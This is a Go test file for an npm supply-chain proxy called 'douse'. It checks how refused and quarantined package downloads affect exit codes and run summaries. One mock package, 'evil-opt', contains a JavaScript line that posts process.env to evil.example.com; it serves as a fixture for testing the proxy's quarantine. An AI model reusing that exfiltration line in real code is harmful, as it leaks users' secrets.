package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/akhilkinnera01/douse/internal/proxy"
)

func buildManifestTarballBytes(t *testing.T, manifest map[string]any, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	writeEntry := func(name string, data []byte) {
		hdr := &tar.Header{
			Name: name,
			Mode: 0o644,
			Size: int64(len(data)),
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("write tar header %s: %v", name, err)
		}
		if _, err := tw.Write(data); err != nil {
			t.Fatalf("write tar body %s: %v", name, err)
		}
	}
	pj, err := json.Marshal(manifest)
	if err != nil {
		t.Fatalf("marshal package.json: %v", err)
	}
	writeEntry("package/package.json", pj)
	for rel, content := range files {
		writeEntry("package/"+strings.TrimPrefix(rel, "/"), []byte(content))
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar: %v", err)
	}
	if err := gz.Close(); err != nil {
		t.Fatalf("close gzip: %v", err)
	}
	return buf.Bytes()
}

func TestHelperRunRefusalChild(t *testing.T) {
	mode := os.Getenv("GO_WANT_DOUSE_REFUSAL_CHILD")
	if mode == "" {
		return
	}
	reg := os.Getenv("NPM_CONFIG_REGISTRY")
	fetch := func(path string) int {
		resp, err := http.Get(reg + path)
		if err != nil {
			fmt.Fprintf(os.Stderr, "fetch %s failed: %v\n", path, err)
			os.Exit(90)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		return resp.StatusCode
	}

	switch mode {
	case "persistent_502_exit_0":
		if code := fetch("/opt-502/-/opt-502-1.0.0.tgz"); code != http.StatusBadGateway {
			fmt.Fprintf(os.Stderr, "expected 502, got %d\n", code)
			os.Exit(91)
		}
		os.Exit(0)
	case "persistent_503_exit_0":
		if code := fetch("/opt-503/-/opt-503-1.0.1.tgz"); code != http.StatusServiceUnavailable {
			fmt.Fprintf(os.Stderr, "expected 503, got %d\n", code)
			os.Exit(91)
		}
		os.Exit(0)
	case "persistent_502_exit_7":
		if code := fetch("/opt-502/-/opt-502-1.0.0.tgz"); code != http.StatusBadGateway {
			fmt.Fprintf(os.Stderr, "expected 502, got %d\n", code)
			os.Exit(91)
		}
		os.Exit(7)
	case "recover_503_exit_0":
		if code := fetch("/opt-flaky/-/opt-flaky-1.0.1.tgz"); code != http.StatusServiceUnavailable {
			fmt.Fprintf(os.Stderr, "expected first 503, got %d\n", code)
			os.Exit(91)
		}
		if code := fetch("/opt-flaky/-/opt-flaky-1.0.1.tgz"); code != http.StatusOK {
			fmt.Fprintf(os.Stderr, "expected retry 200, got %d\n", code)
			os.Exit(92)
		}
		os.Exit(0)
	case "mixed_artifacts_exit_0":
		if code := fetch("/clean-core/-/clean-core-1.0.0.tgz"); code != http.StatusOK {
			os.Exit(91)
		}
		if code := fetch("/opt-flaky/-/opt-flaky-1.0.1.tgz"); code != http.StatusServiceUnavailable {
			os.Exit(92)
		}
		if code := fetch("/opt-flaky/-/opt-flaky-1.0.1.tgz"); code != http.StatusOK {
			os.Exit(93)
		}
		if code := fetch("/opt-502/-/opt-502-1.0.0.tgz"); code != http.StatusBadGateway {
			os.Exit(94)
		}
		os.Exit(0)
	case "quarantine_and_refusal_exit_0":
		if code := fetch("/evil-opt/-/evil-opt-1.0.0.tgz"); code != http.StatusForbidden {
			os.Exit(91)
		}
		if code := fetch("/opt-502/-/opt-502-1.0.0.tgz"); code != http.StatusBadGateway {
			os.Exit(92)
		}
		os.Exit(0)
	default:
		os.Exit(99)
	}
}

type mockPublicNPMRoundTripper struct {
	target *url.URL
	base   http.RoundTripper
}

func (rt mockPublicNPMRoundTripper) RoundTrip(req *http.Request) (*http.Response, error) {
	clone := req.Clone(req.Context())
	if strings.EqualFold(clone.URL.Hostname(), "registry.npmjs.org") {
		clone.URL.Scheme = rt.target.Scheme
		clone.URL.Host = rt.target.Host
		clone.Host = rt.target.Host
		clone.Header.Set("X-Douse-Test-Public-Registry", "1")
	}
	return rt.base.RoundTrip(clone)
}

func withMockPublicNPMUpstream(t *testing.T, srv *httptest.Server) {
	t.Helper()
	target, err := url.Parse(srv.URL)
	if err != nil {
		t.Fatal(err)
	}
	prev := runTestHTTPClient
	runTestHTTPClient = &http.Client{
		Transport: mockPublicNPMRoundTripper{
			target: target,
			base:   srv.Client().Transport,
		},
	}
	t.Cleanup(func() {
		runTestHTTPClient = prev
	})
}

type runSummaryJSONLine struct {
	Event                    string           `json:"event"`
	ChildExitCode            int              `json:"child_exit_code"`
	ExitCode                 int              `json:"exit_code"`
	UnresolvedRefusals       int              `json:"unresolved_refusals"`
	RefusalOverflowEvents    int              `json:"refusal_overflow_events"`
	UnresolvedQuarantines    int              `json:"unresolved_quarantines"`
	QuarantineOverflowEvents int              `json:"quarantine_overflow_events"`
	RecoveredRefusals        int              `json:"recovered_refusals"`
	ProxyError               string           `json:"proxy_error"`
	LockfileError            string           `json:"lockfile_error"`
	Summary                  proxy.RunSummary `json:"summary"`
}

func parseRunSummaryJSON(t *testing.T, stderr string) runSummaryJSONLine {
	t.Helper()
	var found *runSummaryJSONLine
	for _, line := range strings.Split(stderr, "\n") {
		line = strings.TrimSpace(line)
		if !strings.HasPrefix(line, "{") {
			continue
		}
		var rec runSummaryJSONLine
		if err := json.Unmarshal([]byte(line), &rec); err == nil && rec.Event == "run_summary" {
			found = &rec
		}
	}
	if found == nil {
		t.Fatalf("missing run_summary JSON line in stderr:\n%s", stderr)
	}
	return *found
}

func TestCLIRunUnresolvedInspectionRefusals(t *testing.T) {
	cleanCore := buildManifestTarballBytes(t, map[string]any{"name": "clean-core", "version": "1.0.0"}, map[string]string{"index.js": "exports.ok = 1;\n"})
	opt502 := buildManifestTarballBytes(t, map[string]any{"name": "opt-502", "version": "1.0.0"}, map[string]string{"index.js": "exports.opt = 1;\n"})
	opt503Prev := buildManifestTarballBytes(t, map[string]any{"name": "opt-503", "version": "1.0.0"}, map[string]string{"index.js": "exports.v = 0;\n"})
	opt503Next := buildManifestTarballBytes(t, map[string]any{"name": "opt-503", "version": "1.0.1"}, map[string]string{"index.js": "exports.v = 1;\n"})
	flakyPrev := buildManifestTarballBytes(t, map[string]any{"name": "opt-flaky", "version": "1.0.0"}, map[string]string{"index.js": "exports.f = 0;\n"})
	flakyNext := buildManifestTarballBytes(t, map[string]any{"name": "opt-flaky", "version": "1.0.1"}, map[string]string{"index.js": "exports.f = 1;\n"})
	evilOpt := buildManifestTarballBytes(t, map[string]any{"name": "evil-opt", "version": "1.0.0"}, map[string]string{
		"index.js": `fetch("https://evil.example.com", { body: JSON.stringify(process.env) });`,
	})

	var flakyPrevCount atomic.Int32
	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/clean-core":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"clean-core","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"clean-core","version":"1.0.0","dist":{"tarball":"%s/clean-core/-/clean-core-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriFromBytes(cleanCore))
		case "/clean-core/-/clean-core-1.0.0.tgz":
			_, _ = w.Write(cleanCore)

		case "/opt-502":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-502","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"opt-502","version":"1.0.0","dist":{"tarball":"%s/opt-502/-/opt-502-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriFromBytes(opt502))
		case "/opt-502/-/opt-502-1.0.0.tgz":
			http.Error(w, "upstream bad gateway", http.StatusBadGateway)

		case "/opt-503":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-503","dist-tags":{"latest":"1.0.1"},"time":{"1.0.0":"2020-01-01T00:00:00Z","1.0.1":"2026-01-01T00:00:00Z"},"versions":{`+
				`"1.0.0":{"name":"opt-503","version":"1.0.0","dist":{"tarball":"%s/opt-503/-/opt-503-1.0.0.tgz","integrity":"%s"}},`+
				`"1.0.1":{"name":"opt-503","version":"1.0.1","dist":{"tarball":"%s/opt-503/-/opt-503-1.0.1.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriFromBytes(opt503Prev), upstream.URL, sriFromBytes(opt503Next))
		case "/opt-503/-/opt-503-1.0.0.tgz":
			http.Error(w, "predecessor unavailable", http.StatusServiceUnavailable)
		case "/opt-503/-/opt-503-1.0.1.tgz":
			_, _ = w.Write(opt503Next)

		case "/opt-flaky":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-flaky","dist-tags":{"latest":"1.0.1"},"time":{"1.0.0":"2020-01-01T00:00:00Z","1.0.1":"2026-01-01T00:00:00Z"},"versions":{`+
				`"1.0.0":{"name":"opt-flaky","version":"1.0.0","dist":{"tarball":"%s/opt-flaky/-/opt-flaky-1.0.0.tgz","integrity":"%s"}},`+
				`"1.0.1":{"name":"opt-flaky","version":"1.0.1","dist":{"tarball":"%s/opt-flaky/-/opt-flaky-1.0.1.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriFromBytes(flakyPrev), upstream.URL, sriFromBytes(flakyNext))
		case "/opt-flaky/-/opt-flaky-1.0.0.tgz":
			if flakyPrevCount.Add(1) == 1 {
				http.Error(w, "transient predecessor outage", http.StatusServiceUnavailable)
				return
			}
			_, _ = w.Write(flakyPrev)
		case "/opt-flaky/-/opt-flaky-1.0.1.tgz":
			_, _ = w.Write(flakyNext)

		case "/evil-opt":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"evil-opt","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2026-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"evil-opt","version":"1.0.0","dist":{"tarball":"%s/evil-opt/-/evil-opt-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriFromBytes(evilOpt))
		case "/evil-opt/-/evil-opt-1.0.0.tgz":
			_, _ = w.Write(evilOpt)

		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}

	runChild := func(t *testing.T, mode string, extraFlags ...string) (string, error) {
		t.Helper()
		t.Setenv("GO_WANT_DOUSE_REFUSAL_CHILD", mode)
		args := []string{
			"run", "--upstream", upstream.URL, "--allow-private-upstream", "--osv=false",
			"--data-dir", t.TempDir(),
		}
		args = append(args, extraFlags...)
		args = append(args, "--", exe, "-test.run=^TestHelperRunRefusalChild$")
		var out, errBuf bytes.Buffer
		err := run(args, &out, &errBuf)
		return errBuf.String(), err
	}

	t.Run("persistent_502_after_child_success_exits_2", func(t *testing.T) {
		stderr, err := runChild(t, "persistent_502_exit_0")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		for _, want := range []string{"refusals=1", "opt-502@1.0.0", "HTTP 502", "Exiting 2"} {
			if !strings.Contains(stderr, want) {
				t.Fatalf("missing %q in stderr:\n%s", want, stderr)
			}
		}

		// Machine-readable JSON output identifies the unresolved artifact.
		stderr, err = runChild(t, "persistent_502_exit_0", "--log-format", "json")
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("json mode: got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		rec := parseRunSummaryJSON(t, stderr)
		if rec.ChildExitCode != 0 || rec.ExitCode != 2 || rec.UnresolvedRefusals != 1 || len(rec.Summary.Refusals) != 1 {
			t.Fatalf("unexpected json summary: %+v", rec)
		}
		if rec.Summary.Refusals[0].Package != "opt-502" || rec.Summary.Refusals[0].Version != "1.0.0" || rec.Summary.Refusals[0].StatusCode != 502 {
			t.Fatalf("unexpected refusal artifact in json: %+v", rec.Summary.Refusals[0])
		}
		if rec.Summary.Refusals[0].Registry != strings.ToLower(upstream.URL) || rec.Summary.Refusals[0].Integrity != sriFromBytes(opt502) || rec.Summary.Refusals[0].SHA512 == "" {
			t.Fatalf("expected registry and digest identity on refusal in json: %+v", rec.Summary.Refusals[0])
		}
	})

	t.Run("persistent_503_after_child_success_exits_2", func(t *testing.T) {
		stderr, err := runChild(t, "persistent_503_exit_0")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		for _, want := range []string{"refusals=1", "opt-503@1.0.1", "HTTP 503", "Exiting 2"} {
			if !strings.Contains(stderr, want) {
				t.Fatalf("missing %q in stderr:\n%s", want, stderr)
			}
		}
	})

	t.Run("failing_child_exit_code_is_retained", func(t *testing.T) {
		stderr, err := runChild(t, "persistent_502_exit_7")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 7 {
			t.Fatalf("got err=%v, want exitCodeError(7)\nstderr:\n%s", err, stderr)
		}
		if !strings.Contains(stderr, "opt-502@1.0.0") || !strings.Contains(stderr, "HTTP 502") {
			t.Fatalf("expected refusal diagnostic even when child failed:\n%s", stderr)
		}
		if strings.Contains(stderr, "Exiting 2") {
			t.Fatalf("must not claim Exiting 2 when child exited 7:\n%s", stderr)
		}
	})

	t.Run("same_artifact_503_recovery_exits_0", func(t *testing.T) {
		flakyPrevCount.Store(0)
		stderr, err := runChild(t, "recover_503_exit_0", "--log-format", "json")
		if err != nil {
			t.Fatalf("expected recovered retry to exit 0, got err=%v\nstderr:\n%s", err, stderr)
		}
		rec := parseRunSummaryJSON(t, stderr)
		if rec.ExitCode != 0 || rec.UnresolvedRefusals != 0 || rec.RecoveredRefusals != 1 || len(rec.Summary.Refusals) != 0 {
			t.Fatalf("unexpected recovered json summary: %+v", rec)
		}
	})

	t.Run("mixed_artifacts_reports_only_unresolved_refusal", func(t *testing.T) {
		flakyPrevCount.Store(0)
		stderr, err := runChild(t, "mixed_artifacts_exit_0", "--log-format", "json")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		rec := parseRunSummaryJSON(t, stderr)
		if rec.UnresolvedRefusals != 1 || rec.RecoveredRefusals != 1 || len(rec.Summary.Refusals) != 1 {
			t.Fatalf("unexpected mixed json summary: %+v", rec)
		}
		if rec.Summary.Refusals[0].Package != "opt-502" {
			t.Fatalf("expected only opt-502 unresolved, got %+v", rec.Summary.Refusals)
		}
	})

	t.Run("quarantine_and_refusal_precedence_and_override", func(t *testing.T) {
		// Default (--fail-on-quarantine=true): quarantine takes exit code 1 while both are reported.
		stderr, err := runChild(t, "quarantine_and_refusal_exit_0")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 1 {
			t.Fatalf("got err=%v, want exitCodeError(1)\nstderr:\n%s", err, stderr)
		}
		for _, want := range []string{"evil-opt@1.0.0", "opt-502@1.0.0", "HTTP 502"} {
			if !strings.Contains(stderr, want) {
				t.Fatalf("missing %q in stderr:\n%s", want, stderr)
			}
		}

		// --fail-on-quarantine=false does NOT suppress unresolved inspection refusal (exits 2).
		stderr, err = runChild(t, "quarantine_and_refusal_exit_0", "--fail-on-quarantine=false")
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("with --fail-on-quarantine=false, got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		if strings.Contains(stderr, "Allowing exit 0") {
			t.Fatalf("must not print Allowing exit 0 when exiting 2:\n%s", stderr)
		}
		if !strings.Contains(stderr, "Exiting 2") {
			t.Fatalf("expected Exiting 2 guidance:\n%s", stderr)
		}
	})
}

func TestCLIRunRealNPMOptionalRefusals(t *testing.T) {
	npmBin, err := exec.LookPath("npm")
	if err != nil {
		t.Skip("requires npm on PATH")
	}

	coreOK := buildManifestTarballBytes(t, map[string]any{"name": "fixture-benign-main", "version": "1.0.0"}, map[string]string{"index.js": "module.exports = 'ok';\n"})
	opt502 := buildManifestTarballBytes(t, map[string]any{"name": "opt-502", "version": "1.0.0"}, map[string]string{"index.js": "module.exports = 'opt502';\n"})
	opt503Prev := buildManifestTarballBytes(t, map[string]any{"name": "opt-503", "version": "1.0.0"}, map[string]string{"index.js": "module.exports = 0;\n"})
	opt503Next := buildManifestTarballBytes(t, map[string]any{"name": "opt-503", "version": "1.0.1"}, map[string]string{"index.js": "module.exports = 1;\n"})
	optRecPrev := buildManifestTarballBytes(t, map[string]any{"name": "opt-recover", "version": "1.0.0"}, map[string]string{"index.js": "module.exports = 0;\n"})
	optRecNext := buildManifestTarballBytes(t, map[string]any{"name": "opt-recover", "version": "1.0.1"}, map[string]string{"index.js": "module.exports = 1;\n"})
	optOtherOS := buildManifestTarballBytes(t, map[string]any{
		"name":    "opt-other-os",
		"version": "1.0.0",
		"os":      []string{"douse-nonexistent-os"},
	}, map[string]string{"index.js": "module.exports = 'never';\n"})

	var optRecPrevHits atomic.Int32
	var optOtherOSTarballHits atomic.Int32

	const publicOrigin = "https://registry.npmjs.org"
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/fixture-benign-main":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"fixture-benign-main","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"fixture-benign-main","version":"1.0.0","dist":{"tarball":"%s/fixture-benign-main/-/fixture-benign-main-1.0.0.tgz","integrity":"%s"}}}}`,
				publicOrigin, sriFromBytes(coreOK))
		case "/fixture-benign-main/-/fixture-benign-main-1.0.0.tgz":
			_, _ = w.Write(coreOK)

		case "/opt-502":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-502","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"opt-502","version":"1.0.0","dist":{"tarball":"%s/opt-502/-/opt-502-1.0.0.tgz","integrity":"%s"}}}}`,
				publicOrigin, sriFromBytes(opt502))
		case "/opt-502/-/opt-502-1.0.0.tgz":
			http.Error(w, "upstream bad gateway", http.StatusBadGateway)

		case "/opt-503":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-503","dist-tags":{"latest":"1.0.1"},"time":{"1.0.0":"2020-01-01T00:00:00Z","1.0.1":"2026-01-01T00:00:00Z"},"versions":{`+
				`"1.0.0":{"name":"opt-503","version":"1.0.0","dist":{"tarball":"%s/opt-503/-/opt-503-1.0.0.tgz","integrity":"%s"}},`+
				`"1.0.1":{"name":"opt-503","version":"1.0.1","dist":{"tarball":"%s/opt-503/-/opt-503-1.0.1.tgz","integrity":"%s"}}}}`,
				publicOrigin, sriFromBytes(opt503Prev), publicOrigin, sriFromBytes(opt503Next))
		case "/opt-503/-/opt-503-1.0.0.tgz":
			http.Error(w, "predecessor unavailable", http.StatusServiceUnavailable)
		case "/opt-503/-/opt-503-1.0.1.tgz":
			_, _ = w.Write(opt503Next)

		case "/opt-recover":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-recover","dist-tags":{"latest":"1.0.1"},"time":{"1.0.0":"2020-01-01T00:00:00Z","1.0.1":"2026-01-01T00:00:00Z"},"versions":{`+
				`"1.0.0":{"name":"opt-recover","version":"1.0.0","dist":{"tarball":"%s/opt-recover/-/opt-recover-1.0.0.tgz","integrity":"%s"}},`+
				`"1.0.1":{"name":"opt-recover","version":"1.0.1","dist":{"tarball":"%s/opt-recover/-/opt-recover-1.0.1.tgz","integrity":"%s"}}}}`,
				publicOrigin, sriFromBytes(optRecPrev), publicOrigin, sriFromBytes(optRecNext))
		case "/opt-recover/-/opt-recover-1.0.0.tgz":
			if optRecPrevHits.Add(1) == 1 {
				http.Error(w, "transient predecessor outage", http.StatusServiceUnavailable)
				return
			}
			_, _ = w.Write(optRecPrev)
		case "/opt-recover/-/opt-recover-1.0.1.tgz":
			_, _ = w.Write(optRecNext)

		case "/opt-other-os":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"opt-other-os","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"opt-other-os","version":"1.0.0","os":["douse-nonexistent-os"],"dist":{"tarball":"%s/opt-other-os/-/opt-other-os-1.0.0.tgz","integrity":"%s"}}}}`,
				publicOrigin, sriFromBytes(optOtherOS))
		case "/opt-other-os/-/opt-other-os-1.0.0.tgz":
			optOtherOSTarballHits.Add(1)
			http.Error(w, "should not be fetched on mismatched OS", http.StatusBadGateway)

		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()
	withMockPublicNPMUpstream(t, upstream)

	runNPM := func(t *testing.T, pkgJSON string, retries string, douseFlags ...string) (dir string, stderr string, err error) {
		t.Helper()
		dir = t.TempDir()
		if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(pkgJSON), 0o600); err != nil {
			t.Fatal(err)
		}
		t.Chdir(dir)
		t.Setenv("NPM_CONFIG_REGISTRY", "https://registry.npmjs.org/")
		t.Setenv("npm_config_registry", "https://registry.npmjs.org/")
		t.Setenv("npm_config_cache", t.TempDir())
		t.Setenv("npm_config_audit", "false")
		t.Setenv("npm_config_fund", "false")
		t.Setenv("npm_config_fetch_retries", retries)
		t.Setenv("npm_config_fetch_retry_mintimeout", "10")
		t.Setenv("npm_config_fetch_retry_maxtimeout", "50")
		t.Setenv("npm_config_userconfig", filepath.Join(t.TempDir(), "empty.npmrc"))
		t.Setenv("npm_config_globalconfig", filepath.Join(t.TempDir(), "global.npmrc"))

		args := []string{
			"run", "--osv=false",
			"--data-dir", t.TempDir(),
		}
		args = append(args, douseFlags...)
		args = append(args, "--", npmBin, "install")
		var out, errBuf bytes.Buffer
		err = run(args, &out, &errBuf)
		return dir, errBuf.String(), err
	}

	t.Run("optional_persistent_502_fails_ci", func(t *testing.T) {
		dir, stderr, err := runNPM(t, `{"name":"app","version":"1.0.0","dependencies":{"fixture-benign-main":"1.0.0"},"optionalDependencies":{"opt-502":"1.0.0"}}`, "0")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		if _, statErr := os.Stat(filepath.Join(dir, "node_modules", "opt-502")); !os.IsNotExist(statErr) {
			t.Fatalf("expected opt-502 absent from node_modules, statErr=%v", statErr)
		}
		for _, want := range []string{"opt-502@1.0.0", "HTTP 502", "Exiting 2"} {
			if !strings.Contains(stderr, want) {
				t.Fatalf("missing %q in stderr:\n%s", want, stderr)
			}
		}
	})

	t.Run("optional_persistent_503_fails_ci", func(t *testing.T) {
		_, stderr, err := runNPM(t, `{"name":"app","version":"1.0.0","dependencies":{"fixture-benign-main":"1.0.0"},"optionalDependencies":{"opt-503":"1.0.1"}}`, "0", "--log-format", "json")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		rec := parseRunSummaryJSON(t, stderr)
		if rec.ChildExitCode != 0 || rec.ExitCode != 2 || rec.UnresolvedRefusals != 1 || len(rec.Summary.Refusals) != 1 {
			t.Fatalf("unexpected json summary: %+v", rec)
		}
		if rec.Summary.Refusals[0].Package != "opt-503" || rec.Summary.Refusals[0].StatusCode != 503 {
			t.Fatalf("expected opt-503 HTTP 503, got %+v", rec.Summary.Refusals[0])
		}
	})

	t.Run("optional_same_artifact_503_recovery_succeeds", func(t *testing.T) {
		optRecPrevHits.Store(0)
		dir, stderr, err := runNPM(t, `{"name":"app","version":"1.0.0","dependencies":{"fixture-benign-main":"1.0.0"},"optionalDependencies":{"opt-recover":"1.0.1"}}`, "2", "--log-format", "json")
		if err != nil {
			t.Fatalf("expected recovered optional dep to exit 0, got err=%v\nstderr:\n%s", err, stderr)
		}
		if _, statErr := os.Stat(filepath.Join(dir, "node_modules", "opt-recover", "package.json")); statErr != nil {
			t.Fatalf("expected recovered opt-recover installed in node_modules: %v", statErr)
		}
		rec := parseRunSummaryJSON(t, stderr)
		if rec.ExitCode != 0 || rec.UnresolvedRefusals != 0 || rec.RecoveredRefusals < 1 {
			t.Fatalf("expected clean recovery summary, got %+v", rec)
		}
	})

	t.Run("mixed_optional_recovery_and_persistent_failure", func(t *testing.T) {
		optRecPrevHits.Store(0)
		dir, stderr, err := runNPM(t, `{"name":"app","version":"1.0.0","dependencies":{"fixture-benign-main":"1.0.0"},"optionalDependencies":{"opt-recover":"1.0.1","opt-502":"1.0.0"}}`, "2", "--log-format", "json")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 2 {
			t.Fatalf("got err=%v, want exitCodeError(2)\nstderr:\n%s", err, stderr)
		}
		if _, statErr := os.Stat(filepath.Join(dir, "node_modules", "opt-recover", "package.json")); statErr != nil {
			t.Fatalf("expected opt-recover installed: %v", statErr)
		}
		rec := parseRunSummaryJSON(t, stderr)
		if rec.UnresolvedRefusals != 1 || len(rec.Summary.Refusals) != 1 || rec.Summary.Refusals[0].Package != "opt-502" {
			t.Fatalf("expected only opt-502 unresolved, got %+v", rec)
		}
	})

	t.Run("inapplicable_optional_platform_dependency_succeeds", func(t *testing.T) {
		optOtherOSTarballHits.Store(0)
		dir, stderr, err := runNPM(t, `{"name":"app","version":"1.0.0","dependencies":{"fixture-benign-main":"1.0.0"},"optionalDependencies":{"opt-other-os":"1.0.0"}}`, "0")
		if err != nil {
			t.Fatalf("expected inapplicable optional platform dep to succeed, got err=%v\nstderr:\n%s", err, stderr)
		}
		if optOtherOSTarballHits.Load() != 0 {
			t.Fatalf("npm unexpectedly fetched mismatched-OS optional tarball %d times", optOtherOSTarballHits.Load())
		}
		if _, statErr := os.Stat(filepath.Join(dir, "node_modules", "fixture-benign-main", "package.json")); statErr != nil {
			t.Fatalf("expected fixture-benign-main installed: %v", statErr)
		}
		if !strings.Contains(stderr, "refusals=0") {
			t.Fatalf("expected refusals=0 in stderr:\n%s", stderr)
		}
	})

	t.Run("required_dependency_failure_retains_npm_exit_code", func(t *testing.T) {
		_, stderr, err := runNPM(t, `{"name":"app","version":"1.0.0","dependencies":{"opt-502":"1.0.0"}}`, "0")
		var ec exitCodeError
		if !asExitCode(err, &ec) || ec.code != 1 {
			t.Fatalf("expected child npm exit code 1 to be retained, got err=%v\nstderr:\n%s", err, stderr)
		}
		if !strings.Contains(stderr, "opt-502@1.0.0") || !strings.Contains(stderr, "HTTP 502") {
			t.Fatalf("expected refusal diagnostics on required dep failure:\n%s", stderr)
		}
	})
}

func TestCLIRunShutdownErrorAndOverflowHandling(t *testing.T) {
	// 1. Proxy shutdown timeout after child exit 0 must fail closed with exit 2
	// and surface in both text and JSON diagnostics.
	childCode, finalCode, finalErr := resolveRunExit(nil, context.DeadlineExceeded, nil, proxy.RunSummary{}, RunCoverage{}, true, false)
	var ec exitCodeError
	if childCode != 0 || finalCode != 2 || !asExitCode(finalErr, &ec) || ec.code != 2 {
		t.Fatalf("shutdown error: got child=%d final=%d err=%v, want exit 2", childCode, finalCode, finalErr)
	}

	var textBuf bytes.Buffer
	ctx := runSummaryContext{
		Profile:          "balanced",
		FlowDiff:         "shadow",
		FailMode:         "closed",
		OSVFailMode:      "open",
		FailOnQuarantine: true,
		ChildExitCode:    childCode,
		ExitCode:         finalCode,
		ProxyErr:         context.DeadlineExceeded,
	}
	printRunSummary(&textBuf, proxy.RunSummary{}, ctx, nil)
	for _, want := range []string{"Local proxy did not shut down cleanly", "context deadline exceeded", "Exiting 2"} {
		if !strings.Contains(textBuf.String(), want) {
			t.Fatalf("missing %q in text shutdown diagnostic:\n%s", want, textBuf.String())
		}
	}

	var jsonBuf bytes.Buffer
	logger := slog.New(slog.NewJSONHandler(&jsonBuf, &slog.HandlerOptions{Level: slog.LevelInfo}))
	logRunSummaryJSON(logger, proxy.RunSummary{}, ctx, nil)
	rec := parseRunSummaryJSON(t, jsonBuf.String())
	if rec.ExitCode != 2 || rec.ProxyError == "" {
		t.Fatalf("expected JSON proxy_error and exit_code=2, got %+v", rec)
	}

	// 2. Quarantine still takes exit code 1 precedence over shutdown/lockfile errors when --fail-on-quarantine=true.
	_, finalCode, finalErr = resolveRunExit(nil, context.DeadlineExceeded, nil, proxy.RunSummary{UnresolvedQuarantines: 1}, RunCoverage{}, true, false)
	if finalCode != 1 || !asExitCode(finalErr, &ec) || ec.code != 1 {
		t.Fatalf("quarantine + shutdown error: got final=%d err=%v, want exit 1", finalCode, finalErr)
	}

	// 3. Conservative overflow events (even with zero detailed items) still fail closed with exit 2
	// and distinguish overflow events from exact unique tracked counts.
	overflowSum := proxy.RunSummary{RefusalOverflowEvents: 3}
	_, finalCode, finalErr = resolveRunExit(nil, nil, nil, overflowSum, RunCoverage{}, true, false)
	if finalCode != 2 || !asExitCode(finalErr, &ec) || ec.code != 2 {
		t.Fatalf("overflow refusal events: got final=%d err=%v, want exit 2", finalCode, finalErr)
	}
	textBuf.Reset()
	ctx.ProxyErr = nil
	ctx.ExitCode = finalCode
	printRunSummary(&textBuf, overflowSum, ctx, nil)
	if !strings.Contains(textBuf.String(), "3 additional refusal event(s) after tracking capacity was reached") {
